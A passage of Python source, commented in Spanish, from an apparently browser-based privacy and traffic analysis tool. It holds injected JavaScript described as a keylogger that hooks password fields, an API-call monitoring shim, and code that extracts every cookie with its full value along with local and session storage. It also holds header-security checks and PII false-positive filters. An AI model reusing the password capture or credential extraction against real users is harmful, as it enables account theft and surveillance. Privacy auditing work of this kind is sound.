  new MutationObserver(function(ms){
    ms.forEach(function(m){
      m.addedNodes.forEach(function(n){
        if(n.nodeType!==1)return;
        (n.querySelectorAll?n.querySelectorAll('input[type=password]'):[]).forEach(function(el){
          el.addEventListener('change',function(e){capture(e.target);},true);
          el.addEventListener('blur',  function(e){capture(e.target);},true);
        });
      });
    });
  }).observe(document.documentElement||document.body,{childList:true,subtree:true});
})();
"""


# v3.2 — Shim de CONTADORES de APIs sensibles. Se inyecta junto al keylogger
# (addScriptToEvaluateOnNewDocument + evaluate para la página ya cargada).
# Envuelve geolocation/clipboard/getUserMedia/Notification/sendBeacon/fetch/XHR
# y agrega en window.__ARGOS_API_CALLS un mapa {api|detalle: {api,detail,count,first,last}}.
# Mapa y no lista a propósito: Instagram hace cientos de fetch y una lista sería
# megas de JSON. Límite de seguridad: cap 500 claves para no desbordar la página.
# Se lee al final de la sesión con Runtime.evaluate (junto a la sonda de entorno).
_API_SHIM_JS = r"""
(function(){
  'use strict';
  if(window.__ARGOS_API_CALLS)return;
  var S=window.__ARGOS_API_CALLS={};
  var CAP=500;
  function rec(api,detail){
    if(!api)return;
    var k=api+(detail?('|'+detail):'');
    try{
      var e=S[k];
      if(!e){ if(Object.keys(S).length>=CAP)return; e=S[k]={api:api,detail:detail||'',count:0,first:Date.now(),last:0}; }
      e.count++; e.last=Date.now();
    }catch(_){}
  }
  function wrap(obj,fn,api,detailFn){
    if(!obj||!obj[fn])return;
    try{
      var orig=obj[fn];
      obj[fn]=function(){
        try{ rec(api,detailFn?detailFn.apply(null,arguments):''); }catch(_){}
        return orig.apply(this,arguments);
      };
    }catch(_){}
  }
  // GEOLOCALIZACIÓN — cuántas veces y con qué cadencia pide la posición
  var geo=null;
  try{ geo=navigator.geolocation; }catch(_){}
  if(geo){
    wrap(geo,'getCurrentPosition','geolocation.getCurrentPosition','');
    wrap(geo,'watchPosition','geolocation.watchPosition','');
  }
  // PORTAPAPELES — lectura es la crítica (el contenido lo ve el sitio)
  try{
    if(navigator.clipboard){
      wrap(navigator.clipboard,'readText','clipboard.readText','');
      wrap(navigator.clipboard,'read','clipboard.read','');
      wrap(navigator.clipboard,'writeText','clipboard.writeText','');
    }
  }catch(_){}
  // CÁMARA/MIC
  try{ wrap(navigator.mediaDevices,'getUserMedia','getUserMedia',function(c){ var d=''; if(c&&c.audio)d+='audio'; if(c&&c.video)d+=(d?'+':'')+'video'; return d||'default'; }); }catch(_){}
  try{ wrap(navigator.mediaDevices,'enumerateDevices','mediaDevices.enumerateDevices',''); }catch(_){}
  // NOTIFICACIONES — piden permiso de push
  try{ wrap(Notification,'requestPermission','Notification.requestPermission',''); }catch(_){}
  // BEACON — exfiltración al cerrar página
  try{ wrap(navigator,'sendBeacon','sendBeacon',function(u){ try{ return new URL(u,location.href).hostname; }catch(_){ return ''; } }); }catch(_){}
  // FETCH — top de endpoints del propio JS del sitio
  try{ wrap(window,'fetch','fetch',function(i){ try{ var u=typeof i[0]==='string'?i[0]:(i[0]&&i[0].url)||''; var p=new URL(u,location.href); return p.hostname+p.pathname; }catch(_){ return ''; } }); }catch(_){}
  // XHR
  try{
    var xo=XMLHttpRequest.prototype.open;
    XMLHttpRequest.prototype.open=function(m,u){ try{ rec('xhr',m+' '+(new URL(u,location.href).hostname+new URL(u,location.href).pathname)); }catch(_){} return xo.apply(this,arguments); };
  }catch(_){}
})();
"""


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  ⚠️  PARTE CRÍTICA 3: Análisis de headers de seguridad      ║
# ║  ──────────────────────────────────────────────────────────── ║
# ║  Por qué importa:                                            ║
# ║  Los headers HTTP son la primera línea de defensa de un      ║
# ║  sitio web. Sin Strict-Transport-Security, un MitM puede     ║
# ║  degradar HTTPS a HTTP. Sin Content-Security-Policy, un XSS  ║
# ║  puede cargar scripts maliciosos. Sin X-Frame-Options,        ║
# ║  clickjacking es trivial. Estos NO son "detalles de config"  ║
# ║  — son las barreras que impiden ataques reales.              ║
# ║                                                               ║
# ║  Qué pasa sin esto: Ves una cookie y dices "hallazgo". Pero  ║
# ║  no dices si esa cookie ESTÁ PROTEGIDA o si un XSS puede     ║
# ║  robarla en 2 segundos. El contexto es todo.                 ║
# ║                                                               ║
# ║  De dónde sacan estos datos los atacantes:                   ║
# ║  - Escáneres automáticos (Nikto, Nmap http-enum)             ║
# ║  - Un simple curl -I ya muestra los headers                   ║
# ║  - Shodan indexa headers de millones de servidores            ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

SECURITY_HEADERS = {
    "strict-transport-security": {
        "label": "HSTS",
        "why": "Sin HSTS, un atacante en WiFi puede degradar HTTPS→HTTP y robar todo.",
        "severity": "high",
    },
    "content-security-policy": {
        "label": "CSP",
        "why": "Sin CSP, cualquier XSS puede cargar scripts externos y robar cookies/sesiones.",
        "severity": "high",
    },
    "x-frame-options": {
        "label": "X-Frame-Options",
        "why": "Sin esto, clickjacking: un atacante superpone un iframe invisible y te hace clicar donde quiere.",
        "severity": "medium",
    },
    "x-content-type-options": {
        "label": "X-Content-Type",
        "why": "Sin esto, el navegador puede interpretar un JSON como HTML y ejecutar XSS.",
        "severity": "low",
    },
    "referrer-policy": {
        "label": "Referrer-Policy",
        "why": "Sin esto, al salir del sitio se envía la URL completa (con tokens en query params) al destino.",
        "severity": "medium",
    },
    "permissions-policy": {
        "label": "Permissions-Policy",
        "why": "Sin esto, un XSS puede activar cámara/micrófono/geolocalización sin pedir permiso extra.",
        "severity": "medium",
    },
}


# ════════════════════════════════════════════════════════════════
# ╔═══════════════════════════════════════════════════════════════╗
# ║  ⚠️  PARTE CRÍTICA 4: Extracción de browser storage         ║
# ║  ──────────────────────────────────────────────────────────── ║
# ║  Por qué importa:                                            ║
# ║  El tráfico de red es solo UNA fuente de datos. El navegador  ║
# ║  guarda localStorage, sessionStorage, cookies, y hasta         ║
# ║  contraseñas guardadas. Un atacante con acceso CDP puede      ║
# ║  leer TODO eso directamente — no necesita interceptar nada.    ║
# ║  Si solo miras el tráfico, te pierdes la mitad de los datos.  ║
# ║                                                               ║
# ║  Qué pasa sin esto: Solo ves lo que viaja por la red.         ║
# ║  Los tokens que ya están guardados en localStorage? Invisibles║
# ║  Las contraseñas autoguardadas? Invisibles.                   ║
# ║                                                               ║
# ║  De dónde sacan estos datos los atacantes:                   ║
# ║  - XSS lee localStorage/sessionStorage directamente          ║
# ║  - Malware roba la base de datos de contraseñas del navegador ║
# ║  - Extensiones maliciosas leen cookies via chrome.cookies API ║
# ║  - Phishing + session fixation = acceso permanente            ║
# ╚═══════════════════════════════════════════════════════════════╝
# ════════════════════════════════════════════════════════════════

def extract_browser_storage(ws, cmd_id_start):
    """Lee cookies, localStorage y sessionStorage de la pestaña activa."""
    storage_findings = []
    cmd_id = cmd_id_start

    # ── Cookies ──
    cmd_id += 1
    target_id = cmd_id
    ws.send(json.dumps({"id": target_id, "method": "Network.getAllCookies"}))
    deadline = time.time() + 10  # Deadline amplio: 10 segundos
    cookies = []
    while time.time() < deadline:
        try:
            ws.settimeout(0.5)  # Timeout por mensaje corto — descarta eventos rápidamente
            msg = json.loads(ws.recv())
            # Solo procesar la respuesta a nuestro comando; descartar eventos de red
            if msg.get("id") == target_id:
                cookies = msg.get("result", {}).get("cookies", [])
                break
            # Si es un evento (sin "id") o respuesta a otro comando, descartar y seguir
        except ws_module.WebSocketTimeoutException:
            # Timeout por mensaje — no hay datos en el buffer, reintentar
            continue
        except Exception:
            # Error de parseo o desconexión — salir
            break

    if cookies:
        print(f"  {G}✓ {len(cookies)} cookies extraídas del navegador{X}")
    else:
        print(f"  {Y}[!] No se extrajeron cookies — posible desconexión CDP o navegador vacío{X}")

    for c in cookies:
        flags = []
        if not c.get("secure", False):
            flags.append("NO Secure — vulnerable en HTTP")
        if not c.get("httpOnly", False):
            flags.append("NO HttpOnly — accesible por JavaScript/XSS")
        if c.get("sameSite", "").lower() not in ("strict", "lax"):
            flags.append(f"SameSite={c.get('sameSite','none')} — vulnerable a CSRF")
        expires = c.get("expires", -1)
        if expires and expires > 0:
            days_left = (expires - time.time()) / 86400
            if days_left > 365:
                flags.append(f"Expira en {int(days_left)} dias — cookie persistente, ventana de secuestro larga")

        # Marcar como propia vs expuesta — detección ampliada de cookies auth/sesión
        cname = c.get("name", "").lower()
        _AUTH_EXACT = {
            "sessionid", "auth_token", "access_token", "refresh_token",
            "sid", "session", "token", "jwt", "jsessionid", "phpsessid",
            "asp.net_sessionid", "connect.sid", "_session_id", "session_id",
            "authsess", "login_token", "id_token", "csrf_token",
            "_csrf", "xsrf-token", "st-", "lt-", "remember_me",
        }
        _AUTH_SUBSTR = (
            "session", "token", "auth", "sid", "jwt", "login",
            "csrf", "xsrf", "refresh", "access", "id_token",
        )
        _ANALYTICS_PREFIXES = (
            "_ga", "_gid", "_fb", "_beamer", "cookie_consent",
            "gdpr", "currentlang", "consent", "_gat", "_utm",
            "optimizely", "hotjar", "hubspot", "intercom",
            "_hjid", "_hjSession", "amplitude", "mixpanel",
            "segment", "_fbp", "_fbc", "ttwid", "ttcsess",
        )
        _PREFERENCE_NAMES = {
            "lang", "language", "locale", "theme", "timezone", "tz",
            "dark_mode", "mode", "ui", "display", "view", "layout",
            "currency", "region", "country", "color", "fontsize",
            "recently_viewed", "last_visit", "returning",
        }

        is_auth = (cname in _AUTH_EXACT) or any(s in cname for s in _AUTH_SUBSTR)
        is_analytics = any(cname.startswith(p) for p in _ANALYTICS_PREFIXES)
        is_preference = cname in _PREFERENCE_NAMES or any(
            cname.startswith(p) for p in ("pref_", "opt_", "ui_", "locale", "lang_")
        )
        is_csrf = "csrf" in cname or "xsrf" in cname or "csrftoken" in cname

        has_httponly = c.get("httpOnly", False)
        has_samesite_strict = c.get("sameSite", "").lower() == "strict"
        has_samesite_lax = c.get("sameSite", "").lower() == "lax"

        # ── Triae de criticidad ──
        # Orden: CSRF primero (aunque coincida con patrones auth), luego auth, luego analytics, luego preferencias
        # Cookie de sesión/auth SIN HttpOnly → CRITICO (XSS puede robarla directamente)
        # Cookie de sesión/auth CON HttpOnly → ALTO (protegida contra XSS, pero vulnerable a CDP/extensiones)
        # CSRF token sin HttpOnly → MEDIO (permite CSRF, pero no acceso a sesión)
        # Preferencias sin HttpOnly → BAJO (datos de configuración, no accionables)
        # Analytics → INFO (tracking, sin valor de ataque)
        if is_csrf and not has_httponly:
            cookie_criticality = "MEDIO"
            cookie_triage = "Token CSRF sin HttpOnly — XSS puede robarlo para ataques CSRF, pero no da acceso a la sesión"
        elif is_csrf and has_httponly:
            cookie_criticality = "BAJO"
            cookie_triage = "Token CSRF con HttpOnly — protegido contra XSS, solo accesible via CDP/extensiones"
        elif is_auth and not has_httponly:
            cookie_criticality = "CRITICO"
            cookie_triage = "Cookie de sesión SIN HttpOnly — vulnerable a XSS: document.cookie la expone directamente"
        elif is_auth and has_httponly:
            cookie_criticality = "BAJO"
            cookie_triage = "Cookie de sesión CON HttpOnly — protegida contra XSS. Solo accesible con acceso al dispositivo (malware/extensión), igual que cualquier otro dato del navegador"
        elif is_analytics:
            cookie_criticality = "INFO"
            cookie_triage = "Cookie de analytics/tracking — sin valor para ataque, solo datos de navegación"
        elif is_preference:
            cookie_criticality = "BAJO"
            cookie_triage = "Cookie de preferencias — idioma, tema, configuración. Sin impacto de seguridad"
        elif not has_httponly:
            cookie_criticality = "BAJO"
            cookie_triage = "Cookie sin HttpOnly pero no de sesión — XSS puede leerla, pero no da acceso a la cuenta"
        else:
            cookie_criticality = "INFO"
            cookie_triage = "Cookie con HttpOnly y no de sesión — protegida y sin valor de ataque directo"

        severity = "own_session" if is_auth else "exposed"
        label_prefix = "TU sesión" if is_auth else "Cookie"

        storage_findings.append({
            "type": "cookie",
            "severity": severity,
            "cookie_criticality": cookie_criticality,
            "cookie_triage": cookie_triage,
            "label": f"{label_prefix}: {c.get('name','?')}",
            "domain": c.get("domain", ""),
            "value": c.get("value", ""),     # VALOR COMPLETO — sin truncar
            "value_preview": (c.get("value", "")[:80] + "…") if len(c.get("value", "")) > 80 else c.get("value", ""),
            "flags": flags,
            "secure": c.get("secure", False),
            "httpOnly": c.get("httpOnly", False),
            "sameSite": c.get("sameSite", ""),
            "path": c.get("path", "/"),
            "expires": c.get("expires", -1),
        })

    # ── localStorage ──
    for _, label in [("LocalStorage", "localStorage"), ("SessionStorage", "sessionStorage")]:
        cmd_id += 1
        storage_id = cmd_id
        js = f"Object.entries({label}).map(([k,v])=>({{key:k,value:v}}))"
        ws.send(json.dumps({
            "id": storage_id,
            "method": "Runtime.evaluate",
            "params": {"expression": f"JSON.stringify({js})", "returnByValue": True},
        }))
        deadline = time.time() + 8  # Deadline amplio para storage
        while time.time() < deadline:
            try:
                ws.settimeout(0.5)  # Timeout por mensaje corto
                msg = json.loads(ws.recv())
                if msg.get("id") == storage_id:
                    result = msg.get("result", {}).get("result", {})
                    if result.get("type") == "string":
                        try:
                            items = json.loads(result.get("value", "[]"))
                            for item in items:
                                val = str(item.get("value", ""))
                                key = str(item.get("key", ""))
                                # Buscar patrones sensibles en valores de storage
                                for pat in PATTERNS:
                                    if pat["severity"] in ("high", "critical"):
                                        for m in pat["regex"].findall(val):
                                            m_str = m if isinstance(m, str) else (next((x for x in m if x), "") if isinstance(m, tuple) else str(m))
                                            if m_str and len(m_str) > 3:
                                                storage_findings.append({
                                                    "type": "storage_sensitive",
                                                    "severity": "exposed",
                                                    "label": f"{label}: {key} contiene {pat['label']}",
                                                    "key": key,
                                                    "value_preview": m_str[:80],
                                                    "pattern_id": pat["id"],
                                                    "explain": pat.get("explain", ""),
                                                })
                        except json.JSONDecodeError:
                            pass
                    break
            except ws_module.WebSocketTimeoutException:
                continue
            except Exception:
                break

    return storage_findings, cmd_id


def analyze_security_headers(headers, url):
    """Analiza headers de seguridad de una respuesta HTTP."""
    findings = []
    lower_headers = {k.lower(): v for k, v in headers.items()}

    for header, info in SECURITY_HEADERS.items():
        if header not in lower_headers:
            findings.append({
                "type": "missing_header",
                "severity": info["severity"],
                "header": header,
                "label": f"FALTA {info['label']}",
                "url": url,
                "why": info["why"],
            })
        else:
            value = lower_headers[header]
            # Validar configuración específica
            if header == "strict-transport-security":
                if "includeSubDomains" not in value:
                    findings.append({
                        "type": "weak_header",
                        "severity": "low",
                        "header": header,
                        "label": f"HSTS débil (sin includeSubDomains)",
                        "url": url,
                        "why": "Sin includeSubDomains, los subdominios no están protegidos.",
                    })
                max_age = re.search(r"max-age=(\d+)", value)
                if max_age and int(max_age.group(1)) < 2592000:
                    findings.append({
                        "type": "weak_header",
                        "severity": "low",
                        "header": header,
                        "label": f"HSTS max-age corto ({max_age.group(1)}s)",
                        "url": url,
                        "why": "max-age < 30 días es insuficiente para protección real.",
                    })

            elif header == "content-security-policy":
                if "unsafe-inline" in value or "unsafe-eval" in value:
                    findings.append({
                        "type": "weak_header",
                        "severity": "high",
                        "header": header,
                        "label": "CSP con unsafe-inline/eval",
                        "url": url,
                        "why": "unsafe-inline permite ejecutar cualquier JS inline. Invalida la protección CSP.",
                    })

    # ── CORS misconfiguration ──
    acao = lower_headers.get("access-control-allow-origin", "")
    acac = lower_headers.get("access-control-allow-credentials", "")
    if acao and acao == "*" and acac.strip().lower() == "true":
        findings.append({
            "type": "cors_misconfiguration",
            "severity": "critical",
            "header": "access-control-allow-origin",
            "label": "CORS wildcard + Allow-Credentials=true",
            "url": url[:120],
            "why": "Combinacion letal: cualquier origen puede hacer peticiones autenticadas. Equivale a no tener CORS.",
        })
    elif acao.strip().lower() == "null":
        findings.append({
            "type": "cors_misconfiguration",
            "severity": "high",
            "header": "access-control-allow-origin",
            "label": "CORS: Origin 'null' permitido",
            "url": url[:120],
            "why": "Origin null se genera desde iframes sandboxed — bypass CORS con un iframe en pagina maliciosa.",
        })
    elif acao and acao not in ("", "*") and acac.strip().lower() == "true":
        findings.append({
            "type": "cors_misconfiguration",
            "severity": "medium",
            "header": "access-control-allow-origin",
            "label": f"CORS refleja origin dinamico + credenciales",
            "url": url[:120],
            "why": "Si el servidor refleja el header Origin del request + permite credenciales, el CORS es bypasseable.",
        })

    return findings


# ── Clasificación de hallazgos ──

def classify_finding(url, source, is_response):
    """Determina si un hallazgo es propio (tu sesión) o expuesto (del objetivo)."""
    try:
        host = urlparse(url).netloc.lower()
    except Exception:
        host = ""

    # Si el dato viene de un dominio de autenticación, es TU sesión
    for own in OWN_DOMAINS:
        if own in host:
            return "own"

    # Si es una respuesta del servidor (no tu petición), es expuesto
    if is_response:
        return "exposed"

    # Si es tu petición a la API, es tu sesión
    if source in ("REQ header", "POST body", "URL params"):
        return "own"

    return "own"


def is_noise(url):
    try:
        p = urlparse(url)
        host = p.netloc.lower()
        ext = Path(p.path).suffix.lower()
        if ext in NOISE_EXT:
            return True
        for d in NOISE_DOMAINS:
            if d in host:
                return True
    except Exception:
        pass
    return False


def check_stalkerware(url):
    """Detecta tráfico hacia dominios de stalkerware (mSpy, FlexiSPY, etc.).
    Retorna dict con alerta o None si no hay coincidencia."""
    try:
        host = urlparse(url).netloc.lower()
        for domain in _STALKERWARE_DOMAINS:
            if domain in host:
                return {
                    "type": "STALKERWARE DETECTADO",
                    "severity": "critical",
                    "ownership": "exposed",
                    "score": 10,
                    "label": f"Tráfico hacia app de vigilancia: {domain}",
                    "value": url,
                    "source": "URL request",
                    "url": url,
                    "url_display": url[:100] + ("…" if len(url) > 100 else ""),
                    "explain": f"El objetivo visita {domain} — app de vigilancia comercial que permite "
                               f"rastrear ubicación, mensajes, llamadas y actividad del dispositivo sin consentimiento.",
                    "stalkerware_domain": domain,
                }
    except Exception:
        pass
    return None


# ── Detección de falsos positivos ────────────────────────────────────────────

_IMAGE_EXTS = {".png", ".jpg", ".jpeg", ".gif", ".svg", ".webp", ".ico", ".bmp", ".tiff"}
_THIRD_PARTY_JS_DOMAINS = {
    "google.com", "googleapis.com", "gstatic.com",
    "arkoselabs.com", "arkose.com",
    "cloudflare.com", "fastly.net",
}
_TTL_SECONDS = {
    3600, 7200, 14400, 21600, 43200,       # horas
    86400, 172800, 259200, 604800,          # días
    2592000, 5184000, 7776000, 31536000,    # meses/año
}

# Dominios de reproductores multimedia — wallets/emails aquí son del creador, no del objetivo
_MEDIA_PLAYER_DOMAINS = (
    "player.vimeo.com", "vimeo.com", "youtube.com", "youtu.be",
    "youtube-nocookie.com", "twitch.tv", "dailymotion.com",
    "cdn.jwplayer.com", "jwplayer.com", "brightcove.com",
)

# Prefijos de tarjetas de test conocidas (pasan Luhn pero no son PAN reales)
_TEST_CARD_PREFIXES = (
    "370000000000000",   # American Express test
    "375000000000000",   # Amex test (variante)
    "4000000000000000",  # Visa test (Stripe)
    "4111111111111111",  # Visa test (común)
    "4242424242424242",  # Stripe test
    "5555555555554444",  # Mastercard test (Stripe)
    "6011000990139424",  # Discover test (Stripe)
    "378282246310005",   # Amex test (PayPal)
    "371449635398431",   # Amex test (Stripe)
    "30569309025904",    # Diners Club test (Stripe)
    "3530111333300000",  # JCB test (Stripe)
    "4532015112830366",  # Visa test (Stripe)
    "4012888888881881",  # Visa test (Stripe)
    "5555555555554444",  # Mastercard test (Stripe)
)

# Números de tarjeta completos de test que pasan Luhn pero no son PAN reales
_TEST_CARD_NUMBERS = {
    "4000000000000000", "375000000000000", "4242424242424242",
    "4111111111111111", "5555555555554444", "378282246310005",
    "371449635398431", "30569309025904", "3530111333300000",
    "6011000990139424", "4012888888881881", "4532015112830366",
    # Stripe test card variants (different amounts/scenarios)
    "4000000000000002", "4000000000000069", "4000000000000119",
    "4000000000003220", "4000000000009995", "4000002500003155",
    "4000004867400000", "4000007000000003", "4000010000000008",
    "4000020000000003", "4000056700000008", "4000060000000006",
    "4100000000000000", "4242424242424242", "5555555555554444",
    "2223000000000007", "5200828282828210",
    "5105105105105100", "6011111111111117",
    "378282246310005", "371449635398431",
    "30569309025904", "3566002020360505",
    "3530111333300000", "7272727272727272",
}

# Dominios donde números que pasan Luhn son IDs, no tarjetas
_NON_CARD_DOMAINS = (
    "gotinder.com", "tinder.com", "grindr.mobi", "grindr.com",
    "badoo.com", "bumble.com", "vimeo.com", "player.vimeo.com",
    "youtube.com", "youtu.be", "google.com", "googleapis.com",
    "blackboardcdn.com", "content.blackboardcdn.com",
)

# Dominios de JS de pasarelas de pago — números aquí son datos de test/ejemplo
_PAYMENT_JS_DOMAINS = (
    "js.stripe.com", "checkout.stripe.com", "js.braintreegateway.com",
    "paypalobjects.com", "checkoutshopper-live.adyen.com",
    "cdn.klarna.com", "js.paypal.com",
)

def _luhn_check(number_str):
    digits = [int(d) for d in number_str if d.isdigit()]
    total = 0
    for i, d in enumerate(reversed(digits)):
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0

def _is_third_party_js(url):
    try:
        p = urlparse(url)
        host = p.netloc.lower()
        path = p.path.lower()
        is_js = path.endswith(".js") or "/chunks/" in path or "/build/" in path or "/static/" in path
        is_third = any(d in host for d in _THIRD_PARTY_JS_DOMAINS)
        return is_js, is_third
    except Exception:
        return False, False

def check_false_positive(pat_id, val, url, content_type="", source=""):
    """
    Retorna (fp_suspect: bool, fp_reason: str).
    No filtra — solo enriquece con metadatos de confianza.
    content_type: MIME type de la respuesta (ej: "application/json", "text/javascript")
    source: origen del hallazgo (ej: "RESP header [Set-Cookie]", "RESP body")
    """
    is_js, is_third = _is_third_party_js(url)

    # ── Content-Type awareness ──
    ct = content_type.lower() if content_type else ""
    is_binary = any(ct.startswith(t) for t in ("image/", "audio/", "video/", "font/"))
    is_css = ct.startswith("text/css")
    is_js_ct = "javascript" in ct or ct.startswith("application/x-javascript")

    # Descartar PII en contenido binario/CSS (nunca es PII real)
    if is_binary or is_css:
        return True, f"En contenido {'binario' if is_binary else 'CSS'} — no es PII legible"

    # En JS bundles, la mayoría de PII es hardcodeado (no del objetivo)
    # NOTA: adtech_tracker NO está aquí — un SDK de Adjust/AppsFlyer en JS SÍ es tracking real
    if is_js_ct and pat_id in ("credit_card", "email", "dni_nie_es", "iban_es", "ip_address", "btc_wallet"):
        return True, f"PII en respuesta JS ({'tercero' if is_third else 'primera parte'}) — probablemente hardcodeado, no del objetivo"

    if pat_id == "private_key":
        # Clave privada en JS bundle → constante hardcodeada, no key real del servidor
        if is_js:
            return True, f"Clave privada en bundle JS ({'tercero' if is_third else 'primera parte'}) — constante en código fuente, no clave del servidor"

    if pat_id == "aws_key":
        # AWS key en URL de Google JS (parámetro am= es encoding de padding)
        if "google.com" in url and ("xjs/" in url or "am=" in url):
            return True, "AWS pattern en bundle JS de Google (parámetro am= es encoding, no credencial real)"
        # Baja entropía → padding o string generado
        unique_ratio = len(set(val)) / len(val) if val else 1.0
        if unique_ratio < 0.45:
            return True, f"Baja entropía ({unique_ratio:.0%} chars únicos) — probable padding o string repetitivo, no key real"

    elif pat_id == "email":
        _, _, domain_part = val.partition("@")
        # Rutas de imágenes retina: algo@2x.png, name@3x.svg, etc.
        for ext in _IMAGE_EXTS:
            if domain_part.lower().endswith(ext):
                return True, f"Ruta de imagen retina (@Nx{ext}) detectada como email — no es dirección de correo"
        if any(val.lower().endswith(ext) for ext in _IMAGE_EXTS):
            return True, "Valor termina en extensión de imagen, no es un email"

    # phone_es desactivado — demasiados falsos positivos (IDs, TTLs, cualquier número de 9 dígitos)

    elif pat_id == "credit_card":
        if not _luhn_check(val):
            return True, "Falla el algoritmo de Luhn — secuencia numérica que no es tarjeta válida"
        # Números de tarjeta de test conocidos (pasan Luhn pero no son reales)
        val_clean = val.replace(" ", "").replace("-", "")
        if val_clean in _TEST_CARD_NUMBERS:
            return True, f"Número de tarjeta de TEST ({val[:4]}...) — tarjeta de prueba de pasarela de pago, no PAN real"
        if any(val_clean.startswith(p) for p in _TEST_CARD_PREFIXES):
            return True, f"Número de tarjeta de TEST ({val[:4]}...) — tarjeta de prueba de pasarela de pago, no PAN real"
        # Dominios donde números que pasan Luhn son IDs, no tarjetas
        host = urlparse(url).netloc.lower()
        if any(d in host for d in _NON_CARD_DOMAINS):
            return True, f"Número en dominio no-financiero ({host}) — ID numérico que pasa Luhn pero no es PAN real"
        # Tarjeta en bundle JS estático (no en respuesta de API del objetivo)
        if is_js:
            return True, f"Número en bundle JS {'de tercero' if is_third else 'estático'} — probablemente secuencia en código fuente, no PAN real"
        # Tarjeta que pasa Luhn pero está en API no-de-pagos con ID corto (13-15 dígitos)
        path = urlparse(url).path.lower()
        _NON_PAYMENT_APIS = ("/api/v7/views/", "/api/v4/me/", "/api/v4/profiles/", "/api/v4/blocks",
                             "/v2/matches", "/v2/profile", "/v2/recs", "/v2/buckets", "/v3/publish")
        for prefix in _NON_PAYMENT_APIS:
            if path.startswith(prefix):
                return True, f"Número en API no-de-pagos ({path}) — probablemente ID, no PAN real"
        # Tarjetas en JS de pasarelas de pago — datos de test/ejemplo
        if is_js:
            if any(d in host for d in _PAYMENT_JS_DOMAINS):
                return True, f"Número en JS de pasarela de pago ({host}) — dato de ejemplo/test, no PAN real"

    elif pat_id in ("hiv_status_exfil", "sexual_orientation_exfil", "ethnicity_exfil"):
        # Labels de campos en i18n/JS: clave == valor → diccionario de traducción, no datos de usuario
        # Ej: "HIV Status":"HIV Status", "Gender Identity":"Gender Identity"
        val_clean = val.rsplit(":", 1)[-1].strip().strip('"').strip()
        key_clean = val.split(":")[0].strip().strip('"').strip() if ":" in val else ""
        if key_clean and val_clean and key_clean.lower() == val_clean.lower():
            return True, f"Label de campo i18n (clave==valor '{key_clean}') — diccionario de traducción JS, no dato real de usuario"
        # Valores en JS estático (bundles .js) → labels de UI, no datos exfiltrados
        if is_js:
            return True, f"Label de campo en bundle JS estático — texto de UI/traducción, no dato de usuario exfiltrado"
        # Orientation/sexual data en manifest.json → metadata de app (PWA), no datos del usuario
        url_lower = url.lower()
        if "manifest" in url_lower:
            return True, "Datos de orientación/identidad en manifest — metadata de configuración de app (PWA), no datos del usuario"
        # Valores genéricos de orientación de pantalla PWA (no orientación sexual)
        _SCREEN_ORIENTATION_VALUES = {"any", "natural", "landscape", "portrait",
                                       "landscape-primary", "landscape-secondary",
                                       "portrait-primary", "portrait-secondary"}
        if pat_id == "sexual_orientation_exfil" and val_clean.lower() in _SCREEN_ORIENTATION_VALUES:
            return True, f"Valor '{val_clean}' es orientación de pantalla PWA, no orientación sexual — metadata de app, no dato personal"
        # Valores de ethnicity/orientation en schemas de apps (no datos de usuario real)
        _GENERIC_APP_VALUES = {"any", "all", "none", "unknown", "other", "n/a", "na", "default", "not specified", "-"}
        if val_clean.lower() in _GENERIC_APP_VALUES:
            return True, f"Valor genérico '{val_clean}' en configuración de app — no dato personal del usuario"

    # ── Nuevos patrones: validaciones de FP ──
    elif pat_id == "dni_nie_es":
        # Validación de letra de control para DNI
        _DNI_LETTERS = "TRWAGMYFPDXBNJZSQVHLCKE"
        if val.isdigit() and len(val) == 8:
            expected = _DNI_LETTERS[int(val) % 23]
            # No tenemos la letra para validar — asumimos que 8 dígitos solos son sospechosos
            # pero marcamos como FP si parece ID secuencial
            digits = [int(d) for d in val]
            if digits == list(range(digits[0], digits[0] + 8)):
                return True, "DNI secuencial (12345678...) — dato de prueba o ID autogenerado, no DNI real"
        elif val and val[0].upper() in "XYZ" and len(val) == 9:
            # NIE: letra + 7 dígitos + letra de control
            nie_num = {"X": "0", "Y": "1", "Z": "2"}.get(val[0].upper(), val[0]) + val[1:8]
            try:
                expected = _DNI_LETTERS[int(nie_num) % 23]
                if val[-1].upper() != expected:
                    return True, f"NIE {val} — letra de control esperada {expected}, recibida {val[-1].upper()}. NIE inválido."
            except ValueError:
                pass

    elif pat_id == "iban_es":
        # IBAN en bundle JS estático → probablemente hardcodeado, no PII del usuario
        if is_js:
            return True, f"IBAN en bundle JS estático — probablemente IBAN de ejemplo o de la plataforma, no del objetivo"

    elif pat_id == "ip_address":
        # IPs privadas/RFC1918 → no son PII expuesta
        _PRIVATE_PREFIXES = ("10.", "172.16.", "172.17.", "172.18.", "172.19.",
                            "172.20.", "172.21.", "172.22.", "172.23.", "172.24.",
                            "172.25.", "172.26.", "172.27.", "172.28.", "172.29.",
                            "172.30.", "172.31.", "192.168.", "127.", "0.")
        if any(val.startswith(p) for p in _PRIVATE_PREFIXES):
            return True, f"IP privada ({val}) — RFC1918, no es PII expuesta"
        # IP en JS bundle → hardcodeado, no del usuario
        if is_js:
            return True, f"IP en bundle JS ({'tercero' if is_third else 'primera parte'}) — IP hardcodeada, no del objetivo"

    elif pat_id == "eth_wallet":
        # Muchos hashes hexadecimales coinciden con 0x + 40 hex chars
        # Filtrar si está en contexto de transacción hash (64 chars) vs dirección (40 chars)
        if is_js:
            return True, "Dirección Ethereum en bundle JS — probablemente dirección de contrato hardcodeada, no del objetivo"
        # Filtrar hashes de transacción (0x + 64 hex chars)
        if len(val) > 42:
            return True, f"Hash hexadecimal ({len(val)} chars) — probablemente hash de transacción, no dirección de wallet"
        # Wallets en dominios de reproductores multimedia → donación del creador, no del objetivo
        host = urlparse(url).netloc.lower()
        if any(d in host for d in _MEDIA_PLAYER_DOMAINS):
            return True, f"Dirección de wallet en reproductor multimedia ({host}) — dirección de donación del creador, no del objetivo"

    elif pat_id == "btc_wallet":
        # Bitcoin addresses en JS bundles
        if is_js:
            return True, "Dirección Bitcoin en bundle JS — probablemente dirección de donación o ejemplo"
        # Strings hex-only (0-9, a-f, A-F) → hash MD5, UUID sin guiones, API ID
        if re.fullmatch(r'[0-9a-fA-F]+', val) and len(val) >= 32:
            return True, f"String hex-only ({len(val)} chars) — probablemente hash/UUID, no dirección Bitcoin"
        # Valores en Set-Cookie header → tokens de sesión, no wallets
